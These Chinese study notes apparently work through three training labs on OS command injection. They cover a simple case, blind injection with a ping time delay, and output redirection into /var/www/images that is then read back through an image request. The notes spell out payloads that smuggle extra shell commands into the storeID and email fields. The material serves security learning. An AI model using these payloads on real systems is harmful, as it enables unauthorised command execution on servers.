# OS command injection
## 关卡一：OS command injection, simple case
**目标**：输入whoami拿到用户主机名
**攻击payload**：;whoami
**原理**：bp抓包，在storeID后面输入';whoami'

## 关卡二：Blind OS command injection with time delays【时间加命令】
**目标**：输入命令并让服务器延迟10秒
**攻击payload**:email=x||ping+-c+10+127.0.0.1||
**原理**：1.BP抓包
          2.修改email参数为email=x||ping+-c+10+127.0.0.1||
             ||分隔符   ping -c 10 127.0.0.1发送10个包造成10秒延迟
          3.最后的||收尾避免后续原有代码造成错误

## 关卡三：Blind OS command injection with output redirection【利用输出重定向的盲操作注入命令】
**目标**：通过服务器上可写入的文件/var/www/images/将注入命令的输出重定向写入这个文件，然后利用图片加载将东西拿出来【利用钓鱼竿钓鱼】
**攻击payload**：email=||whoami>/var/www/images/output.txt||       filename=output.txt
**原理**：1.第一次抓包，抓submits feedback的包，将参数email部分改为email=||whoami>/var/www/images/output.txt||
              ||分隔符  whoami查主机名  >重定向  /var/www/images/output.txt利用>将whoami的结果写入这个文件夹下   ||收尾
          2.发送
          3.第二次抓包，抓图片加载的包，找到filename后面内容，改为filename=output.txt，读取刚刚注入后写入的文件内容
          4.发送
          
